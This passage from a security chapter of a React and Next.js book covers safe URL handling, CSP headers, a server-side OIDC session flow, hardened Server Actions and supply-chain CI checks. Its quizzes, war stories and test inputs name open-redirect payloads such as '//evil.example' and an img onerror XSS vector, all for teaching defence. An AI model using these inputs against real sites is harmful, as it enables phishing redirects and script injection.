  if (input.startsWith("//") || input.startsWith("/\\")) return fallback;
  try {
    const url = new URL(input, INTERNAL_BASE);
    if (url.origin !== INTERNAL_BASE) return fallback;
    return `${url.pathname}${url.search}${url.hash}`;
  } catch {
    return fallback;
  }
}
```

```tsx
// src/security/SafeExternalLink.tsx
import type { ComponentProps } from "react";
import { checkExternalUrl } from "./safeUrl";

type SafeExternalLinkProps = Omit<ComponentProps<"a">, "href" | "target" | "rel"> & {
  href: string | null | undefined;
};

export function SafeExternalLink({ href, children, className, ...rest }: SafeExternalLinkProps) {
  const check = checkExternalUrl(href);
  if (!check.ok) {
    // Render the text without a link instead of a dangerous or broken one.
    return <span className={className}>{children}</span>;
  }
  return (
    <a {...rest} className={className} href={check.url.href} target="_blank" rel="noopener noreferrer nofollow ugc">
      {children}
    </a>
  );
}
```

Here `rest` gets its type from `ComponentProps<"a">` and comes from *our* code, not from user data. The rule is about never spreading **untrusted** objects.

### 5. CSP for PulseBoard on Static Web Apps

**staticwebapp.config.json** (security headers only; [Chapter 16](#react-azure-deploy) shows the full file)

```json
{
  "globalHeaders": {
    "Content-Security-Policy": "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data: https://media.pulsestream.example; font-src 'self'; connect-src 'self' https://api.pulsestream.example https://*.in.applicationinsights.azure.com; frame-ancestors 'none'; base-uri 'self'; form-action 'self'; object-src 'none'; upgrade-insecure-requests; report-uri /api/csp-report; report-to csp",
    "Reporting-Endpoints": "csp=\"/api/csp-report\"",
    "Strict-Transport-Security": "max-age=63072000; includeSubDomains; preload",
    "X-Content-Type-Options": "nosniff",
    "X-Frame-Options": "DENY",
    "Referrer-Policy": "strict-origin-when-cross-origin",
    "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
    "Cross-Origin-Opener-Policy": "same-origin"
  }
}
```

Notes:
- The Application Insights data host comes from the `IngestionEndpoint` in your connection string. Check yours and allow exactly that host if you can.
- React's `style` prop sets styles through the DOM's style API, which `style-src 'self'` does not block. Libraries that add `<style>` tags while the app runs will need a hash, a nonce or another method. Find them during the Report-Only phase.
- When you are ready, add `require-trusted-types-for 'script'; trusted-types dompurify` (DOMPurify's default policy name; add any policy names your other libraries create).

### 6. Nonce-based CSP in Next.js 16 with proxy.ts (shape only)

This follows the Next.js CSP guide. Check it for your version, especially the matcher and the dynamic rendering rules.

```ts
// proxy.ts  (Next.js 16: replaces middleware.ts and runs on Node.js)
import { NextResponse, type NextRequest } from "next/server";

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString("base64");
  const isDev = process.env.NODE_ENV === "development";

  const csp = [
    "default-src 'self'",
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'${isDev ? " 'unsafe-eval'" : ""}`,
    `style-src 'self' 'nonce-${nonce}'`,
    "img-src 'self' blob: data: https://media.pulsestream.example",
    "font-src 'self'",
    "connect-src 'self' https://*.in.applicationinsights.azure.com",
    "object-src 'none'",
    "base-uri 'self'",
    "form-action 'self'",
    "frame-ancestors 'none'",
    "upgrade-insecure-requests",
    "report-to csp",
  ].join("; ");

  // Next.js reads the nonce from the REQUEST's CSP header while rendering.
  const requestHeaders = new Headers(request.headers);
  requestHeaders.set("x-nonce", nonce);
  requestHeaders.set("Content-Security-Policy", csp);

  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set("Content-Security-Policy", csp);
  response.headers.set("Reporting-Endpoints", 'csp="/api/csp-report"');
  return response;
}

export const config = {
  matcher: [
    {
      // Skip API routes, static assets and prefetches, which don't need a nonce.
      source: "/((?!api|_next/static|_next/image|favicon.ico).*)",
      missing: [
        { type: "header", key: "next-router-prefetch" },
        { type: "header", key: "purpose", value: "prefetch" },
      ],
    },
  ],
};
```

```tsx
// app/layout.tsx  (reading the nonce for a third-party script; Next.js requires a default export here)
import type { ReactNode } from "react";
import { headers } from "next/headers";
import Script from "next/script";

type RootLayoutProps = { children: ReactNode };

export default async function RootLayout({ children }: RootLayoutProps) {
  const nonce = (await headers()).get("x-nonce") ?? undefined;
  return (
    <html lang="en">
      <body>
        {children}
        <Script src="/vendor/consent-banner.js" strategy="afterInteractive" nonce={nonce} />
      </body>
    </html>
  );
}
```

> **Watch out!** Reading `headers()` makes the route render for each request. That is the cost of nonces. Public pages that can be cached (like a Drop landing page that Front Door caches) may do better with a hash-based policy. Check the Next.js guide section on static and dynamic rendering before you decide.

### 7. A BFF session flow in Next.js route handlers (shape only)

The BFF keeps tokens on the server. This outline works with any OIDC provider (PulseStream uses Microsoft Entra). It checks the ID token with `jose` and keeps sessions behind an interface. In production, refresh tokens before they expire and keep sessions in a shared store such as Redis.

```ts
// lib/oidc-config.ts
import "server-only";

function required(name: string): string {
  const value = process.env[name];
  if (!value) throw new Error(`Missing environment variable ${name}`);
  return value;
}

// Read lazily at request time, so one build can be deployed to every environment.
export function getOidcConfig() {
  return {
    issuer: required("OIDC_ISSUER"),
    authorizeUrl: required("OIDC_AUTHORIZE_URL"),
    tokenUrl: required("OIDC_TOKEN_URL"),
    jwksUrl: required("OIDC_JWKS_URL"),
    clientId: required("OIDC_CLIENT_ID"),
    // From Key Vault via App Settings. Prefer a certificate or federated credential over a secret.
    clientSecret: required("OIDC_CLIENT_SECRET"),
    redirectUri: required("OIDC_REDIRECT_URI"),
    apiScope: required("PULSE_API_SCOPE"),
  } as const;
}

export const PENDING_LOGIN_COOKIE = "__Host-ps_oidc";
```

```ts
// lib/session.ts
import "server-only";
import { randomBytes } from "node:crypto";
import { cookies } from "next/headers";

export type Role = "viewer" | "creator" | "staff";

export type Session = {
  userId: string;
  roles: readonly Role[];
  accessToken: string;
  refreshToken: string | null;
  expiresAt: number;
};

export type SessionStore = {
  get(id: string): Promise<Session | null>;
  set(id: string, session: Session, ttlSeconds: number): Promise<void>;
  delete(id: string): Promise<void>;
};

// Development only: a Map breaks as soon as you run two instances. Use Redis in production.
const memory = new Map<string, Session>();
export const sessionStore: SessionStore = {
  async get(id) { return memory.get(id) ?? null; },
  async set(id, session) { memory.set(id, session); },
  async delete(id) { memory.delete(id); },
};

export const SESSION_COOKIE = "__Host-ps_session";
const SESSION_TTL_SECONDS = 60 * 60 * 8;

export async function createSession(session: Session): Promise<void> {
  const id = randomBytes(32).toString("base64url");
  await sessionStore.set(id, session, SESSION_TTL_SECONDS);
  (await cookies()).set(SESSION_COOKIE, id, {
    httpOnly: true,
    secure: true,
    sameSite: "lax",
    path: "/",
    maxAge: SESSION_TTL_SECONDS,
  });
}

export async function getSession(): Promise<Session | null> {
  const id = (await cookies()).get(SESSION_COOKIE)?.value;
  if (!id) return null;
  const session = await sessionStore.get(id);
  if (!session || session.expiresAt < Date.now()) return null;
  return session;
}

export async function destroySession(): Promise<void> {
  const store = await cookies();
  const id = store.get(SESSION_COOKIE)?.value;
  if (id) await sessionStore.delete(id);
  store.delete(SESSION_COOKIE);
}
```

```ts
// app/api/auth/login/route.ts
import { NextResponse, type NextRequest } from "next/server";
import { cookies } from "next/headers";
import { createHash, randomBytes } from "node:crypto";
import { getOidcConfig, PENDING_LOGIN_COOKIE } from "@/lib/oidc-config";
import { safeRedirectPath } from "@/lib/safe-url";

export async function GET(request: NextRequest) {
  const oidc = getOidcConfig();
  const verifier = randomBytes(32).toString("base64url");
  const challenge = createHash("sha256").update(verifier).digest("base64url");
  const state = randomBytes(16).toString("base64url");
  const nonce = randomBytes(16).toString("base64url");
  const returnTo = safeRedirectPath(request.nextUrl.searchParams.get("returnTo"));

  // SameSite=Lax is sent on the top-level GET redirect back from the identity provider.
  (await cookies()).set(PENDING_LOGIN_COOKIE, JSON.stringify({ state, nonce, verifier, returnTo }), {
    httpOnly: true,
    secure: true,
    sameSite: "lax",
    path: "/",
    maxAge: 600,
  });

  const authorize = new URL(oidc.authorizeUrl);
  authorize.search = new URLSearchParams({
    response_type: "code",
    client_id: oidc.clientId,
    redirect_uri: oidc.redirectUri,
    scope: `openid profile offline_access ${oidc.apiScope}`,
    code_challenge: challenge,
    code_challenge_method: "S256",
    state,
    nonce,
  }).toString();

  return NextResponse.redirect(authorize);
}
```

```ts
// app/api/auth/callback/route.ts
import { NextResponse, type NextRequest } from "next/server";
import { cookies } from "next/headers";
import { createRemoteJWKSet, jwtVerify } from "jose";
import { getOidcConfig, PENDING_LOGIN_COOKIE } from "@/lib/oidc-config";
import { createSession, type Role } from "@/lib/session";
import { safeRedirectPath } from "@/lib/safe-url";

type PendingLogin = { state: string; nonce: string; verifier: string; returnTo: string };
type TokenResponse = { access_token: string; refresh_token?: string; id_token: string; expires_in: number };

const KNOWN_ROLES: readonly Role[] = ["viewer", "creator", "staff"];

function fail(request: NextRequest, reason: string) {
  return NextResponse.redirect(new URL(`/signin-error?reason=${encodeURIComponent(reason)}`, request.url));
}

export async function GET(request: NextRequest) {
  const oidc = getOidcConfig();
  const store = await cookies();
  const raw = store.get(PENDING_LOGIN_COOKIE)?.value;
  store.delete(PENDING_LOGIN_COOKIE); // one use only

  const code = request.nextUrl.searchParams.get("code");
  const state = request.nextUrl.searchParams.get("state");
  if (!raw || !code || !state) return fail(request, "missing");

  const pending = JSON.parse(raw) as PendingLogin;
  if (pending.state !== state) return fail(request, "state");

  const tokenResponse = await fetch(oidc.tokenUrl, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({
      grant_type: "authorization_code",
      code,
      redirect_uri: oidc.redirectUri,
      client_id: oidc.clientId,
      client_secret: oidc.clientSecret,
      code_verifier: pending.verifier,
    }),
  });
  if (!tokenResponse.ok) return fail(request, "token");
  const tokens = (await tokenResponse.json()) as TokenResponse;

  const jwks = createRemoteJWKSet(new URL(oidc.jwksUrl));
  const { payload } = await jwtVerify(tokens.id_token, jwks, {
    issuer: oidc.issuer,
    audience: oidc.clientId,
  });
  if (payload.nonce !== pending.nonce || typeof payload.sub !== "string") return fail(request, "id_token");

  const claimedRoles = Array.isArray(payload.roles) ? payload.roles : [];
  const roles = KNOWN_ROLES.filter((role) => claimedRoles.includes(role));

  await createSession({
    userId: payload.sub,
    roles: roles.length > 0 ? roles : ["viewer"],
    accessToken: tokens.access_token,
    refreshToken: tokens.refresh_token ?? null,
    expiresAt: Date.now() + tokens.expires_in * 1000,
  });

  return NextResponse.redirect(new URL(safeRedirectPath(pending.returnTo), request.url));
}
```

```ts
// app/api/bff/[...path]/route.ts  (the browser calls this; it calls Amit's API)
import type { NextRequest } from "next/server";
import { getSession } from "@/lib/session";

type RouteContext = { params: Promise<{ path: string[] }> };

const ALLOWED_PREFIXES = ["creators", "drops", "me"];

function sameOrigin(request: NextRequest): boolean {
  // Route handlers don't get the Server Action origin check, so do it yourself.
  const origin = request.headers.get("origin");
  return origin !== null && origin === process.env.PUBLIC_ORIGIN;
}

async function forward(request: NextRequest, { params }: RouteContext): Promise<Response> {
  const session = await getSession();
  if (!session) return Response.json({ error: "unauthenticated" }, { status: 401 });

  const isRead = request.method === "GET" || request.method === "HEAD";
  if (!isRead && !sameOrigin(request)) return Response.json({ error: "bad origin" }, { status: 403 });

  const { path } = await params;
  // Block path traversal: "creators/../admin" must never reach the API.
  if (path.some((segment) => segment === "." || segment === ".." || /[\\/]/.test(segment))) {
    return Response.json({ error: "bad path" }, { status: 400 });
  }
  if (!ALLOWED_PREFIXES.includes(path[0] ?? "")) return Response.json({ error: "not found" }, { status: 404 });

  const upstream = new URL(`${process.env.PULSE_API_BASE_URL}/${path.map(encodeURIComponent).join("/")}`);
  upstream.search = request.nextUrl.search;

  const apiResponse = await fetch(upstream, {
    method: request.method,
    headers: {
      Authorization: `Bearer ${session.accessToken}`,
      "Content-Type": request.headers.get("content-type") ?? "application/json",
      "x-correlation-id": request.headers.get("x-correlation-id") ?? crypto.randomUUID(),
    },
    body: isRead ? undefined : await request.arrayBuffer(),
  });

  return new Response(apiResponse.body, {
    status: apiResponse.status,
    headers: {
      "Content-Type": apiResponse.headers.get("content-type") ?? "application/json",
      "Cache-Control": "private, no-store",
    },
  });
}

export async function GET(request: NextRequest, context: RouteContext) { return forward(request, context); }
export async function POST(request: NextRequest, context: RouteContext) { return forward(request, context); }
export async function PUT(request: NextRequest, context: RouteContext) { return forward(request, context); }
export async function DELETE(request: NextRequest, context: RouteContext) { return forward(request, context); }
```

### 8. A hardened Server Action: authenticate, validate, authorise, sanitise

The bio editor now saves through a Server Action that treats every request as hostile (possibly an attack).

```ts
// lib/auth.ts
import "server-only";
import { cache } from "react";
import { redirect } from "next/navigation";
import { getSession, type Role } from "./session";

export type CurrentUser = { id: string; roles: readonly Role[] };

// cache() dedupes the lookup within one request.
export const getCurrentUser = cache(async (): Promise<CurrentUser | null> => {
  const session = await getSession();
  return session ? { id: session.userId, roles: session.roles } : null;
});

export async function requireUser(): Promise<CurrentUser> {
  const user = await getCurrentUser();
  if (!user) redirect("/api/auth/login");
  return user;
}
```

```ts
// lib/rate-limit.ts
import "server-only";

type Bucket = { count: number; resetAt: number };
// Per-instance fixed window. Behind several instances, back this with Redis.
const buckets = new Map<string, Bucket>();

export function rateLimit(key: string, limit: number, windowSeconds: number): boolean {
  const now = Date.now();
  const bucket = buckets.get(key);
  if (!bucket || bucket.resetAt <= now) {
    buckets.set(key, { count: 1, resetAt: now + windowSeconds * 1000 });
    return true;
  }
  bucket.count += 1;
  return bucket.count <= limit;
}
```

```ts
// lib/dal/creators.ts  (data access layer: the only module that talks to the Creators API)
import "server-only";
import type { CurrentUser } from "../auth";

type CreatorRecord = {
  id: string;
  handle: string;
  displayName: string;
  bioHtml: string;
  email: string;
  payoutAccountId: string | null;
  ownerUserId: string;
  managerUserIds: string[];
};

// What Client Components may see. Nothing else crosses the boundary.
export type PublicCreatorDTO = Pick<CreatorRecord, "id" | "handle" | "displayName" | "bioHtml">;

async function fetchCreator(idOrHandle: string): Promise<CreatorRecord | null> {
  const response = await fetch(`${process.env.PULSE_API_BASE_URL}/internal/creators/${encodeURIComponent(idOrHandle)}`, {
    headers: { Authorization: `Bearer ${process.env.PULSE_SERVICE_TOKEN}` },
  });
  if (response.status === 404) return null;
  if (!response.ok) throw new Error(`Creators API returned ${response.status}`);
  return (await response.json()) as CreatorRecord;
}

export async function getPublicCreator(handle: string): Promise<PublicCreatorDTO | null> {
  const record = await fetchCreator(handle);
  if (!record) return null;
  const { id, displayName, bioHtml } = record;
  return { id, handle: record.handle, displayName, bioHtml };
}

export async function canEditCreator(user: CurrentUser, creatorId: string): Promise<boolean> {
  if (user.roles.includes("staff")) return true;
  const record = await fetchCreator(creatorId);
  return record !== null && (record.ownerUserId === user.id || record.managerUserIds.includes(user.id));
}

export async function saveCreatorBio(creatorId: string, bioHtml: string): Promise<{ handle: string }> {
  const response = await fetch(`${process.env.PULSE_API_BASE_URL}/internal/creators/${encodeURIComponent(creatorId)}/bio`, {
    method: "PUT",
    headers: { Authorization: `Bearer ${process.env.PULSE_SERVICE_TOKEN}`, "Content-Type": "application/json" },
    body: JSON.stringify({ bioHtml }),
  });
  if (!response.ok) throw new Error(`Saving bio failed with ${response.status}`);
  return (await response.json()) as { handle: string };
}
```

```ts
// app/creators/[handle]/edit/actions.ts
"use server";

import { z } from "zod";
import { updateTag } from "next/cache";
import { requireUser } from "@/lib/auth";
import { rateLimit } from "@/lib/rate-limit";
import { canEditCreator, saveCreatorBio } from "@/lib/dal/creators";
import { sanitizeRichTextOnServer } from "@/lib/sanitize.server";

// Not exported: a "use server" file may only export async functions.
const UpdateBioInput = z.object({
  creatorId: z.uuid(),
  bioHtml: z.string().max(10_000, "Bios can be up to 10,000 characters."),
});

export type UpdateBioState =
  | { status: "idle" }
  | { status: "saved"; savedAt: string }
  | { status: "error"; message: string; fieldErrors?: Partial<Record<string, string[]>> };

export async function updateBio(_previous: UpdateBioState, formData: FormData): Promise<UpdateBioState> {
  // 1. Authenticate. This function is a public POST endpoint, whatever the UI looks like.
  const user = await requireUser();

  // 2. Rate limit per user.
  if (!rateLimit(`bio:${user.id}`, 10, 60)) {
    return { status: "error", message: "Too many saves. Try again in a minute." };
  }

  // 3. Validate the shape. Types don't exist at runtime; this does.
  const parsed = UpdateBioInput.safeParse({
    creatorId: formData.get("creatorId"),
    bioHtml: formData.get("bioHtml"),
  });
  if (!parsed.success) {
    return {
      status: "error",
      message: "Please check the highlighted fields.",
      fieldErrors: z.flattenError(parsed.error).fieldErrors,
    };
  }

  // 4. Authorise THIS user for THIS creator. Changing the hidden creatorId must not work.
  if (!(await canEditCreator(user, parsed.data.creatorId))) {
    return { status: "error", message: "You can't edit this profile." };
  }

  // 5. Sanitise on write. Render-time sanitising stays on as a second layer.
  const clean = sanitizeRichTextOnServer(parsed.data.bioHtml);

  // 6. Save, then expire the cached profile so the creator sees their change at once.
  const { handle } = await saveCreatorBio(parsed.data.creatorId, clean);
  updateTag(`creator:${handle}`);

  return { status: "saved", savedAt: new Date().toISOString() };
}
```

This is the experimental taint seat belt, if you turn on `experimental.taint` in `next.config.ts` (shape only; check the react.dev reference before you rely on it):

```ts
// lib/dal/taint.ts
import "server-only";
import { experimental_taintObjectReference, experimental_taintUniqueValue } from "react";

export function taintRecord(record: object): void {
  experimental_taintObjectReference("Raw creator records must not reach Client Components. Use PublicCreatorDTO.", record);
}

export function taintServiceToken(token: string, owner: object): void {
  experimental_taintUniqueValue("The service token must never be sent to the browser.", owner, token);
}
```

### 9. Supply-chain checks in CI

**.npmrc**

```bash
# Install scripts run with your CI credentials. Allow-list instead (see the guardrails).
ignore-scripts=true
# Exact versions when someone runs "npm install some-package".
save-exact=true
```

**.github/dependabot.yml**

```yaml
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule:
      interval: weekly
    # Let new releases age before we adopt them. Option names change: check the Dependabot docs.
    cooldown:
      default-days: 5
    groups:
      react-and-next:
        patterns: ["react", "react-dom", "next", "react-server-dom-*"]
    open-pull-requests-limit: 10
```

```js
// scripts/check-rsc-baseline.mjs
// Fails the build if any React Server Components package is below the patched baseline.
// Next.js bundles its own copy, so also check "next" against the version named in the
// Next.js advisory for your release line (set MIN_NEXT_VERSION in the workflow).
import { readFileSync } from "node:fs";

const RSC_PACKAGES = ["react-server-dom-webpack", "react-server-dom-parcel", "react-server-dom-turbopack"];
// From the React advisories: 19.0.4, 19.1.5 and 19.2.4 are the patched baselines.
const BASELINES = { "19.0": 4, "19.1": 5, "19.2": 4 };

const parse = (version) => version.split("-")[0].split(".").map(Number);

function isPatchedRsc(version) {
  const [major, minor, patch] = parse(version);
  if (major !== 19) return false; // unknown line: make a human look
  if (minor >= 3) return true;
  const min = BASELINES[`19.${minor}`];
  return min !== undefined && patch >= min;
}

function atLeast(version, minimum) {
  const a = parse(version);
  const b = parse(minimum);
  for (let i = 0; i < 3; i += 1) {
    if (a[i] !== b[i]) return a[i] > b[i];
  }
  return true;
}

const lock = JSON.parse(readFileSync("package-lock.json", "utf8"));
const failures = [];

for (const [path, info] of Object.entries(lock.packages ?? {})) {
  if (!info.version) continue; // linked workspace packages have no version
  const name = path.split("node_modules/").pop();
  if (RSC_PACKAGES.includes(name) && !isPatchedRsc(info.version)) {
    failures.push(`${name}@${info.version} (${path})`);
  }
  if (name === "next" && process.env.MIN_NEXT_VERSION && !atLeast(info.version, process.env.MIN_NEXT_VERSION)) {
    failures.push(`next@${info.version} is below ${process.env.MIN_NEXT_VERSION}`);
  }
}

if (failures.length > 0) {
  console.error("Unpatched React Server Components code found:\n  " + failures.join("\n  "));
  process.exit(1);
}
console.log("RSC baseline check passed.");
```

```yaml
# .github/workflows/dependency-audit.yml
name: dependency-audit

on:
  pull_request:
  schedule:
    - cron: "0 3 * * *" # nightly: new advisories appear for old code
  workflow_dispatch:

permissions:
  contents: read

jobs:
  audit:
    runs-on: ubuntu-latest
    env:
      MIN_NEXT_VERSION: ${{ vars.MIN_NEXT_VERSION }} # updated by hand when an advisory lands
    steps:
      # In production, pin actions to a full commit SHA.
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 24
          cache: npm

      - name: Install exactly what the lockfile says
        run: npm ci --ignore-scripts

      - name: Verify registry signatures and provenance
        run: npm audit signatures

      - name: Fail on high or critical advisories in runtime dependencies
        run: npm audit --omit=dev --audit-level=high

      - name: React Server Components baseline
        run: node scripts/check-rsc-baseline.mjs

      - name: Generate SBOM
        run: npm sbom --sbom-format cyclonedx > sbom.cdx.json

      - uses: actions/upload-artifact@v4
        with:
          name: sbom-${{ github.sha }}
          path: sbom.cdx.json

  review:
    if: github.event_name == 'pull_request'
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
    steps:
      - uses: actions/checkout@v4
      - name: Summarise and gate dependency changes in this PR
        uses: actions/dependency-review-action@v4
        with:
          fail-on-severity: high
          comment-summary-in-pr: always
```

> **Mini-challenge:** A teammate "simplifies" `safeRedirectPath` to `return input?.startsWith("/") ? input : fallback;`. Which inputs now get through, and where does a viewer arrive?

<details><summary>Answer</summary>

`//evil.example` and `/\evil.example` both start with `/`. Browsers treat both as protocol-relative (the next part is a host name). So after a real sign-in, the viewer arrives at the attacker's site: the year-4 phishing war story again. The origin check after `new URL(input, INTERNAL_BASE)` does the real work.

</details>

### Production guardrails

Swati asks the same thing at every box: "How can I see that it's true?" For example, for the tokens, she opens DevTools on the live site and looks into `localStorage`. An empty list is an answer. "I think so" isn't.
- [ ] A lint rule bans `dangerouslySetInnerHTML` everywhere except `SafeRichText` and the server `CreatorBio` (for example with `no-restricted-syntax`, or `react/no-danger` with an override for those files).
- [ ] A lint rule bans `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval` and `new Function` in app code.
- [ ] Every URL from a user goes through `checkExternalUrl`, and every redirect through `safeRedirectPath`.
- [ ] No spreading of objects parsed from JSON, CMS data or API responses onto elements.
- [ ] Rich text is cleaned on save (server) **and** on render, with one shared allow-list. DOMPurify is updated every month.
- [ ] CSP is **blocking** (not only Report-Only) on both apps. No `'unsafe-inline'` in `script-src`, a tight `connect-src`, `frame-ancestors 'none'` and a watched report endpoint.
- [ ] Trusted Types run in Report-Only, with an owner and a date for blocking.
- [ ] No tokens in `localStorage` or `sessionStorage`. PulseStream Web uses the BFF, and PulseBoard uses Static Web Apps sign-in.
- [ ] Session cookies are `__Host-`, `HttpOnly`, `Secure` and `SameSite=Lax` or stricter.
- [ ] Every route handler that changes data checks `Origin`. No data changes on `GET`.
- [ ] Every Server Function checks the user, checks input with Zod, checks permission for each object, limits the request rate and returns typed errors.
- [ ] Modules that use secrets or data start with `import "server-only"`. Client Components get DTOs only.
- [ ] CI uses `npm ci`, `npm audit signatures`, an audit check, the RSC minimum version check, dependency review and an SBOM for each build.
- [ ] Install scripts are off by default, with a clear allow-list. A Web Platform team member reviews new dependencies.
- [ ] A written plan for warnings exists, with named owners (Vivek, Manoj, Suresh, Ritu). The steps are: list affected apps → patch → release → temporary WAF rule → check → review meeting.
- [ ] Every app shows its live framework and React versions at a version endpoint, so checking takes seconds.

## War stories

In one of these stories, the team's own code did nothing wrong. Look for the door that stood open.

> **Production war story: the worm that made friends.** One of the most famous XSS incidents happened on a large social network in the mid-2000s. The site had filters, but a user found a way to put a script into his profile. The filters blocked obvious things like `<script>` but missed unusual ways of writing it. Anyone who viewed the profile ran the script. It added the author as a friend and copied the attack into the *viewer's* profile. It spread to over a million profiles in about a day. The site had to go offline to clean up.
>
> The lessons are the same as in PulseStream's Act 1. Blocklist filters fail, and stored XSS on profiles spreads like a worm. The fix is an allow-list sanitiser plus several layers of defence.

> **Production war story: the CDN that changed owners.** In 2024, the domain of a popular polyfill service (code that adds missing browser features) changed owners. The code it served began to send some visitors to harmful pages, on the many sites that loaded it with a simple script tag.
>
> - Sites that hosted their polyfills themselves, or used Subresource Integrity, were not affected.
> - Sites with a strict CSP that did not allow the domain never loaded it.
>
> If you load a script from a host you do not control, you trust every future owner of that domain.

> **Production war story: the login link that led away.** Year 4, PulseStream. A phishing email reached thousands of viewers with a real link: `https://www.pulsestream.example/login?returnTo=https://pulsestream-verify.example`. After a real login, the app sent viewers to a fake "verify your payment method" page. The links passed every "check the domain before you click" training, because the domain *was* real. Vivek's fix was `safeRedirectPath`, used in the BFF and in the SPA, plus 40 tests with harmful inputs (`//evil.example`, `/\evil.example`, `https:evil.example`, encoded forms). Swati added them to the security regression tests (tests that stop old bugs coming back).

## Interview corner

"I use DOMPurify" names a tool. "A creator's bio can run code in a viewer's browser, so I clean it" names the danger, too. Interviewers for senior roles wait for the second kind of answer. So say the threat first, then your defence.

**Q: React escapes JSX, so how can a React app have XSS?**
A: Escaping covers text and attribute values. XSS comes through things React does not treat as text. Examples are `dangerouslySetInnerHTML`, and URLs in `href` and `src` (`javascript:` or `data:`). Others are spreading untrusted objects as props, direct DOM access through refs, and hand-written script tags in server HTML. More on this in [Tier 2](#react-interview-tier2).

**Q: Where should a React app keep access tokens?**
A: Ideally nowhere in the browser. A BFF keeps tokens on the server and gives the browser an `HttpOnly`, `Secure`, `SameSite` session cookie. Then XSS cannot steal a long-lived login. If you must use a pure SPA, keep tokens in memory or `sessionStorage`, make them short-lived and accept the risk. Then mention CSRF, because cookies bring it back. Practise the follow-up questions in [Tier 3](#react-interview-tier3).

**Q: Why are Server Functions a security boundary, and how do you protect one?**
A: Every `"use server"` function is a public POST endpoint. Check who the user is. Check every argument while the app runs (Zod). Check permission for each object, to stop IDOR. Limit the request rate, and return only the data the client needs. Next.js adds an Origin check against CSRF, but that is not a permission check. See [Tier 3](#react-interview-tier3).

**Q: Explain a nonce-based CSP and its cost in Next.js.**
A: A new random nonce for each response goes into the CSP header and onto every real script tag. Added scripts do not have it. In Next.js you create it in `proxy.ts`, and the framework adds it during rendering. The cost: pages with nonces must render dynamically. So you lose static generation and edge caching for them. Hash-based SRI is an experimental alternative.

**Q: A critical warning arrives for your framework. What do you do in the next four hours?**
A:

1. Find affected apps with SBOMs and lockfiles (including what the framework includes).
2. Add a temporary WAF rule.
3. Patch, and release through staging with quick tests.
4. Check the running version.
5. Remove the WAF rule only after the check.
6. Hold a review meeting and watch for more warnings.

React2Shell needed three rounds. Practise this as a scenario in the [practical round](#react-interview-practical).

## Check your understanding

1. A bio has a `script` element and an `img` with an `onerror` handler. It is rendered through `innerHTML`. Which one runs?

<details><summary>Answer</summary>

Only the `img` handler. Scripts added through `innerHTML` do not run, but event attributes do. That is why Rohan's regex fixed nothing.

</details>

2. Why clean bios when you save **and** when you show them?

<details><summary>Answer</summary>

Cleaning on save protects every reader (iOS, emails, search results). Cleaning on render covers rows written before the fix or by other services. It also applies sanitiser updates to old content.

</details>

3. Your CSP has `connect-src 'self'`. Can a harmful script still get a token out?

<details><summary>Answer</summary>

Possibly, through a loose `img-src` or a full page move, which CSP does not limit. A tight CSP makes the ways out fewer. Keeping tokens out of JavaScript removes the prize.

</details>

4. You move tokens into `HttpOnly` cookies and do nothing else. What happens?

<details><summary>Answer</summary>

Token theft stops, but CSRF returns, because the browser now adds the login automatically. Add `SameSite`, an `Origin` check on routes that change data, and no data changes on `GET`.

</details>

5. A Server Action checks input with Zod and checks that the user is signed in. Is it safe?

<details><summary>Answer</summary>

Not yet. It must check that this user may act on this object. Otherwise anyone can edit any creator by changing an ID (IDOR).

</details>

6. A framework warning arrives at 09:00. Do you add a WAF rule or patch?

<details><summary>Answer</summary>

Both, at the same time. The WAF rule gives you hours while you patch, release and check every live version. Remove it only after checking, and expect more warnings.

</details>

## Key takeaways

- React escapes text by default. Your risk is in `dangerouslySetInnerHTML`, URLs, spread props and going around React to the DOM.
- Do not store HTML if you can avoid it. If you must, clean it with DOMPurify and an allow-list, on save **and** on render.
- Read URLs with `URL`: allow only listed link protocols, and redirect only to your own origin.
- A strict CSP (nonces for server-rendered pages, `'self'` plus hashes for static SPAs) stops added scripts. A tight `connect-src` stops data being sent out. Report-Only is a step, not the end.
- Trusted Types (supported in React 19.3) put the DOM's dangerous sinks behind one checked policy.
- Any JavaScript on your page can read any token that JavaScript can read. Use a BFF or platform sign-in with `HttpOnly` cookies. Then handle CSRF with SameSite and Origin checks.
- Server Functions are public endpoints. Check the user, check input with Zod, check permission for each object, and pass only DTOs to Client Components. Use `server-only` so that leaks fail the build.
- React2Shell (CVE-2025-55182, 3 December 2025) showed that your framework includes React's server code, that patching takes several rounds, and that a WAF rule is only temporary.
- Supply-chain safety is part of frontend security: `npm ci`, reviewed lockfiles, cooldowns, provenance checks, SBOMs, few dependencies and no surprise install scripts.

## Next steps

- [Chapter 16 · Deploying React and Next.js to Azure](#react-azure-deploy)
- [Chapter 12 · SSR, Server Components and React 19](#react-server-components)

## Sources

- react.dev, "Common components (e.g. `<div>`)", the `dangerouslySetInnerHTML` section: https://react.dev/reference/react-dom/components/common
- react.dev, "Server Functions": https://react.dev/reference/rsc/server-functions
- react.dev, "'use server'": https://react.dev/reference/rsc/use-server
- react.dev, "experimental_taintObjectReference": https://react.dev/reference/react/experimental_taintObjectReference
- React blog, "Critical Security Vulnerability in React Server Components" (3 December 2025) and follow-up posts: https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components
- NVD entry for CVE-2025-55182: https://nvd.nist.gov/vuln/detail/CVE-2025-55182
- Next.js docs, "How to set a Content Security Policy (CSP)": https://nextjs.org/docs/app/guides/content-security-policy
- Next.js docs, "How to think about data security": https://nextjs.org/docs/app/guides/data-security
- Next.js docs, `proxy.js` file convention: https://nextjs.org/docs/app/api-reference/file-conventions/proxy
- Next.js security advisories on GitHub: https://github.com/vercel/next.js/security/advisories
- DOMPurify: https://github.com/cure53/DOMPurify
- MDN, Content Security Policy: https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP
- MDN, Trusted Types API: https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API
